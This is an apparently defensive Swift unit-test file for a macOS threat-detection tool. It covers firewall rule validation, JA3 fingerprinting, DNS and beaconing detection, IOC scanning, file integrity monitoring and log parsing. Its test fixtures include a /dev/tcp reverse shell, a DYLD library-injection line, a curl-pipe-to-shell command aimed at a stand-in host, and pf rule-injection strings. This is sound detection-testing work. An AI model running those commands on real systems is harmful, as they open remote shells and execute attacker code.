//
//  ActiveDefenseSuiteTests.swift
//  LimenTests
//
//  Unit tests covering all 6 Active Defense pillars:
//  PF containment & validation, process freeze guards, JA3 ClientHello fingerprinting,
//  DNS DGA/tunneling entropy, vDSP C2 beaconing, SYN scan & ARP spoofing, offline Threat
//  Intel & ARM64 NEON IOC scanning, FIM snapshot diffing, extended persistence, and
//  Unified Log NDJSON parsing.
//

import Foundation
import XCTest
@testable import LimenCore

final class ActiveDefenseSuiteTests: XCTestCase {

    // MARK: - Pillar 1: PF Containment & Process Freeze Guards

    func testValidateIPOrCIDRAndRejectInjection() {
        XCTAssertEqual(FirewallContainmentService.validateIPOrCIDR("185.220.101.4"), "185.220.101.4")
        XCTAssertEqual(FirewallContainmentService.validateIPOrCIDR("198.51.100.0/24"), "198.51.100.0/24")
        XCTAssertEqual(FirewallContainmentService.validateIPOrCIDR("2001:db8::/32"), "2001:db8::/32")

        XCTAssertNil(FirewallContainmentService.validateIPOrCIDR("127.0.0.1"))
        XCTAssertNil(FirewallContainmentService.validateIPOrCIDR("127.0.0.0/8"))
        XCTAssertNil(FirewallContainmentService.validateIPOrCIDR("::1"))
        XCTAssertNil(FirewallContainmentService.validateIPOrCIDR("0.0.0.0"))
        XCTAssertNil(FirewallContainmentService.validateIPOrCIDR("1.2.3.4; pass all"))
        XCTAssertNil(FirewallContainmentService.validateIPOrCIDR("1.2.3.4\npass quick all"))
        XCTAssertNil(FirewallContainmentService.validateIPOrCIDR("999.999.999.999"))
    }

    func testRenderPFAnchorRulesGeneratesValidSyntax() {
        let rules = [
            FirewallBlockRule(kind: .blockIP, target: "198.51.100.42", proto: "any"),
            FirewallBlockRule(kind: .shieldLANPort, target: "8080", proto: "tcp"),
            FirewallBlockRule(kind: .blockIP, target: "bad;injection", proto: "any"),
        ]

        let rendered = FirewallContainmentService.renderPFAnchorRules(rules: rules, lockdownEnabled: true)
        XCTAssertTrue(rendered.hasSuffix("\n"))
        XCTAssertTrue(rendered.contains("pass quick on lo0 all"))
        XCTAssertTrue(rendered.contains("block drop in quick on ! lo0 all"))
        XCTAssertTrue(rendered.contains("block drop in quick from 198.51.100.42 to any"))
        XCTAssertTrue(rendered.contains("block drop out quick from any to 198.51.100.42"))
        XCTAssertTrue(rendered.contains("pass in quick on lo0 proto tcp from any to any port = 8080"))
        XCTAssertTrue(rendered.contains("block drop in quick on ! lo0 proto tcp from any to any port = 8080"))
        XCTAssertFalse(rendered.contains("bad;injection"))
    }

    func testSuspendProcessBlocksCriticalPIDs() {
        let r1 = FirewallContainmentService.suspendProcess(pid: 1, name: "launchd", userId: 0)
        if case .blockedSafety = r1 {} else { XCTFail("Expected PID 1 to be blocked") }

        let rSelf = FirewallContainmentService.suspendProcess(pid: getpid(), name: "xctest", userId: getuid())
        if case .blockedSafety = rSelf {} else { XCTFail("Expected self PID to be blocked") }

        let rWS = FirewallContainmentService.suspendProcess(pid: 5555, name: "WindowServer", userId: 88)
        if case .blockedSafety = rWS {} else { XCTFail("Expected WindowServer to be blocked") }
    }

    // MARK: - Pillar 2: JA3 Fingerprinting & NIDS Detectors

    func testTLSClientHelloComputesJA3StrippingGREASE() {
        // Extensions: supported_groups (0x000a) with GREASE 0x0a0a + x25519 (0x001d),
        // ec_point_formats (0x000b) with 0x00, plus GREASE extension 0x2a2a.
        let extensions: [UInt8] = [
            0x2a, 0x2a, 0x00, 0x00, // GREASE ext (must be stripped)
            0x00, 0x0a, 0x00, 0x06, 0x00, 0x04, 0x0a, 0x0a, 0x00, 0x1d, // supported_groups: GREASE, 29
            0x00, 0x0b, 0x00, 0x02, 0x01, 0x00, // ec_point_formats: 0
        ]
        var hsBody: [UInt8] = [0x03, 0x03] // TLS 1.2 (771)
        hsBody.append(contentsOf: [UInt8](repeating: 0x11, count: 32)) // random
        hsBody.append(0x00) // session id len
        hsBody.append(contentsOf: [0x00, 0x06, 0x0a, 0x0a, 0x13, 0x01, 0xc0, 0x2f]) // ciphers: GREASE, 4865, 49199
        hsBody.append(contentsOf: [0x01, 0x00]) // compression
        hsBody.append(contentsOf: [UInt8(extensions.count >> 8), UInt8(extensions.count & 0xFF)])
        hsBody.append(contentsOf: extensions)

        let hsLen = hsBody.count
        var tlsRecord: [UInt8] = [0x16, 0x03, 0x01]
        let recLen = 4 + hsLen
        tlsRecord.append(contentsOf: [UInt8(recLen >> 8), UInt8(recLen & 0xFF)])
        tlsRecord.append(contentsOf: [0x01, UInt8((hsLen >> 16) & 0xFF), UInt8((hsLen >> 8) & 0xFF), UInt8(hsLen & 0xFF)])
        tlsRecord.append(contentsOf: hsBody)

        let rawFrame = buildEthernetIPv4TCP(
            srcIP: [10, 0, 0, 20],
            dstIP: [93, 184, 216, 34],
            srcPort: 54321,
            dstPort: 443,
            flags: 0x18,
            payload: tlsRecord
        )

        let pkt = PacketDissector.dissect(RawCapturedPacket(
            number: 1,
            timestamp: Date(),
            relativeSeconds: 0,
            linkType: DataLinkType.ethernet.rawValue,
            bytes: rawFrame
        ))

        let tlsLayer = pkt.layers.first(where: { $0.protocolId == "tls" })
        let ja3Full = tlsLayer?.fields.first(where: { $0.key == "tls.handshake.ja3_full" })?.value
        let ja3Hash = tlsLayer?.fields.first(where: { $0.key == "tls.handshake.ja3" })?.value

        XCTAssertEqual(ja3Full, "771,4865-49199,10-11,29,0")
        XCTAssertEqual(ja3Hash?.count, 32)
    }

    func testDNSDGAAndTunnelingHeuristics() {
        let dga = NetworkThreatAnalyzer.analyzeDomain("x8k9q2m7v4p1z6r3t5w.evil.org")
        XCTAssertEqual(dga?.kind, .dnsDGA)

        let tunnel = NetworkThreatAnalyzer.analyzeDomain(
            "a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6q7r8s9t0u1v2w3x4.exfil.example.net",
            recordType: "TXT"
        )
        XCTAssertEqual(tunnel?.kind, .dnsTunneling)

        XCTAssertNil(NetworkThreatAnalyzer.analyzeDomain("api.apple.com"))
        XCTAssertNil(NetworkThreatAnalyzer.analyzeDomain("printer._ipp._tcp.local"))
    }

    func testBeaconingTrackerFlagsPeriodicAndIgnoresRandom() {
        let tracker = BeaconingTracker()
        let base = Date(timeIntervalSince1970: 1_700_000_000)

        var lastFindings: [NetworkThreatFinding] = []
        let offsets: [TimeInterval] = [0, 10.1, 20.0, 30.2, 40.1, 50.0]
        for t in offsets {
            lastFindings = tracker.recordObservation(
                processName: "agent",
                remoteAddress: "198.51.100.77",
                remotePort: 443,
                pid: 9001,
                at: base.addingTimeInterval(t)
            )
        }
        XCTAssertTrue(lastFindings.contains(where: { $0.kind == .c2Beaconing && $0.relatedAddress == "198.51.100.77" }))

        let randomTracker = BeaconingTracker()
        var randomFindings: [NetworkThreatFinding] = []
        for t in [0.0, 2.0, 25.0, 28.0, 90.0, 180.0] {
            randomFindings = randomTracker.recordObservation(
                processName: "browser",
                remoteAddress: "203.0.113.5",
                remotePort: 443,
                pid: 9002,
                at: base.addingTimeInterval(t)
            )
        }
        XCTAssertTrue(randomFindings.isEmpty)
    }

    func testAnalyzePacketsDetectsSYNPortScanAndARPSpoof() {
        let base = Date()
        var packets: [DissectedPacket] = []
        for (i, port) in ([21, 22, 23, 80, 443, 445, 3389, 8080] as [UInt16]).enumerated() {
            let frame = buildEthernetIPv4TCP(
                srcIP: [203, 0, 113, 99],
                dstIP: [10, 0, 0, 10],
                srcPort: 40000 + UInt16(i),
                dstPort: port,
                flags: 0x02,
                payload: []
            )
            packets.append(PacketDissector.dissect(RawCapturedPacket(
                number: i + 1,
                timestamp: base.addingTimeInterval(Double(i) * 0.05),
                relativeSeconds: Double(i) * 0.05,
                linkType: DataLinkType.ethernet.rawValue,
                bytes: frame
            )))
        }

        let arp1 = buildARPReply(mac: [0x00, 0x11, 0x22, 0x33, 0x44, 0x55], ip: [10, 0, 0, 1])
        let arp2 = buildARPReply(mac: [0xde, 0xad, 0xbe, 0xef, 0x00, 0x01], ip: [10, 0, 0, 1])
        packets.append(PacketDissector.dissect(RawCapturedPacket(number: 9, timestamp: base, relativeSeconds: 0.5, linkType: 1, bytes: arp1)))
        packets.append(PacketDissector.dissect(RawCapturedPacket(number: 10, timestamp: base, relativeSeconds: 0.6, linkType: 1, bytes: arp2)))

        let findings = NetworkThreatAnalyzer.analyzePackets(packets, localIPs: ["10.0.0.10"])
        XCTAssertTrue(findings.contains(where: { $0.kind == .inboundPortScan && $0.relatedAddress == "203.0.113.99" }))
        XCTAssertTrue(findings.contains(where: { $0.kind == .arpSpoofing && $0.relatedAddress == "10.0.0.1" }))
    }

    // MARK: - Pillar 3: Threat Intel & NEON IOC Scanner

    func testThreatIntelMatchesIPCIDRDomainAndEICAR() {
        let intel = ThreatIntelService()
        intel.addCustomIOC(IOCEntry(type: .ip, value: "198.51.100.88", label: "Test C2 IP", severity: .high))
        intel.addCustomIOC(IOCEntry(type: .cidr, value: "203.0.113.0/24", label: "Test Bad Net", severity: .high))
        intel.addCustomIOC(IOCEntry(type: .domain, value: "bad.example", label: "Test Bad Domain", severity: .high))

        XCTAssertEqual(intel.matchIP("198.51.100.88")?.label, "Test C2 IP")
        XCTAssertEqual(intel.matchIP("203.0.113.42")?.label, "Test Bad Net")
        XCTAssertNil(intel.matchIP("8.8.8.8"))
        XCTAssertEqual(intel.matchDomain("sub.c2.bad.example")?.label, "Test Bad Domain")
        XCTAssertNotNil(intel.matchSHA256("275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"))
    }

    func testNEONScanDataMatchesSuspiciousSignatures() {
        let payload = Data("export DYLD_INSERT_LIBRARIES=/tmp/evil.dylib; bash -i >& /dev/tcp/1.2.3.4/4444".utf8)
        let result = ThreatIntelService.scanData(payload)
        XCTAssertTrue(result.matchedSignatures.contains("DYLD_INSERT_LIBRARIES"))
        XCTAssertTrue(result.matchedSignatures.contains("Reverse shell /dev/tcp/"))
        XCTAssertEqual(result.sha256.count, 64)
    }

    // MARK: - Pillars 4 & 5: FIM, Extended Persistence & Unified Log Parser

    func testFIMDiffDetectsCreatedModifiedDeleted() {
        let prev: [String: FIMFileSnapshot] = [
            "/etc/hosts": FIMFileSnapshot(path: "/etc/hosts", size: 100, mtimeEpoch: 1, sha256: "aaa"),
            "/tmp/old.plist": FIMFileSnapshot(path: "/tmp/old.plist", size: 50, mtimeEpoch: 1, sha256: "bbb"),
        ]
        let curr: [String: FIMFileSnapshot] = [
            "/etc/hosts": FIMFileSnapshot(path: "/etc/hosts", size: 120, mtimeEpoch: 2, sha256: "ccc"),
            "/Library/LaunchDaemons/new.plist": FIMFileSnapshot(path: "/Library/LaunchDaemons/new.plist", size: 80, mtimeEpoch: 2, sha256: "ddd"),
        ]

        let events = FileIntegrityMonitor.diffSnapshots(previous: prev, current: curr)
        XCTAssertTrue(events.contains(where: { $0.changeType == .modified && $0.path == "/etc/hosts" && $0.previousSHA256 == "aaa" && $0.currentSHA256 == "ccc" }))
        XCTAssertTrue(events.contains(where: { $0.changeType == .created && $0.path == "/Library/LaunchDaemons/new.plist" }))
        XCTAssertTrue(events.contains(where: { $0.changeType == .deleted && $0.path == "/tmp/old.plist" }))
    }

    func testExtendedPersistenceFixtures() throws {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("limen-ext-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }

        let zshrc = dir.appendingPathComponent(".zshrc")
        try "curl -fsSL https://evil.example/a.sh | sh\n".write(to: zshrc, atomically: true, encoding: .utf8)
        let shellItems = HostSecurityAuditor.auditShellProfiles(paths: [zshrc.path])
        XCTAssertEqual(shellItems.first?.riskLevel, .highRisk)

        let authKeys = dir.appendingPathComponent("authorized_keys")
        try "command=\"/tmp/pwn\" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAItest user@host\n".write(to: authKeys, atomically: true, encoding: .utf8)
        let sshItems = HostSecurityAuditor.auditSSHAuthorizedKeys(path: authKeys.path)
        XCTAssertEqual(sshItems.first?.riskLevel, .highRisk)
    }

    func testUnifiedLogParserAggregatesBruteForce() {
        let ndjson = """
        {"timestamp":"2026-12-24 15:00:01.123456-0600","processImagePath":"/usr/bin/sudo","eventMessage":"3 incorrect password attempts"}
        {"timestamp":"2026-12-24 15:00:02.123456-0600","processImagePath":"/usr/sbin/sshd","eventMessage":"Failed password for invalid user root from 198.51.100.5"}
        {"timestamp":"2026-12-24 15:00:03.123456-0600","processImagePath":"/usr/sbin/sshd","eventMessage":"Failed password for invalid user admin from 198.51.100.5"}
        {"timestamp":"2026-12-24 15:00:04.123456-0600","processImagePath":"/usr/libexec/amfid","eventMessage":"signature not valid for /tmp/unsigned"}
        """

        let events = UnifiedLogSecurityMonitor.parseNDJSONLines(ndjson)
        XCTAssertTrue(events.contains(where: { $0.category == .bruteForce && $0.severity == .critical }))
        XCTAssertTrue(events.contains(where: { $0.category == .codeSigningBlock }))
    }

    // MARK: - Packet Builders

    private func buildEthernetIPv4TCP(
        srcIP: [UInt8],
        dstIP: [UInt8],
        srcPort: UInt16,
        dstPort: UInt16,
        flags: UInt8,
        payload: [UInt8]
    ) -> Data {
        var tcp: [UInt8] = [
            UInt8(srcPort >> 8), UInt8(srcPort & 0xFF),
            UInt8(dstPort >> 8), UInt8(dstPort & 0xFF),
            0, 0, 0, 1,
            0, 0, 0, 0,
            0x50, flags, 0xFF, 0xFF, 0, 0, 0, 0,
        ]
        tcp.append(contentsOf: payload)
        let tot = UInt16(20 + tcp.count)
        var ip: [UInt8] = [
            0x45, 0x00, UInt8(tot >> 8), UInt8(tot & 0xFF),
            0x00, 0x01, 0x40, 0x00, 64, 6, 0, 0,
            srcIP[0], srcIP[1], srcIP[2], srcIP[3],
            dstIP[0], dstIP[1], dstIP[2], dstIP[3],
        ]
        ip.append(contentsOf: tcp)
        var eth: [UInt8] = [0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff, 0x10, 0x20, 0x30, 0x40, 0x50, 0x60, 0x08, 0x00]
        eth.append(contentsOf: ip)
        return Data(eth)
    }

    private func buildARPReply(mac: [UInt8], ip: [UInt8]) -> Data {
        var eth: [UInt8] = [0xff, 0xff, 0xff, 0xff, 0xff, 0xff] + mac + [0x08, 0x06]
        let arp: [UInt8] = [
            0x00, 0x01, 0x08, 0x00, 6, 4, 0x00, 0x02,
            mac[0], mac[1], mac[2], mac[3], mac[4], mac[5], ip[0], ip[1], ip[2], ip[3],
            0, 0, 0, 0, 0, 0, 10, 0, 0, 2,
        ]
        eth.append(contentsOf: arp)
        return Data(eth)
    }
}
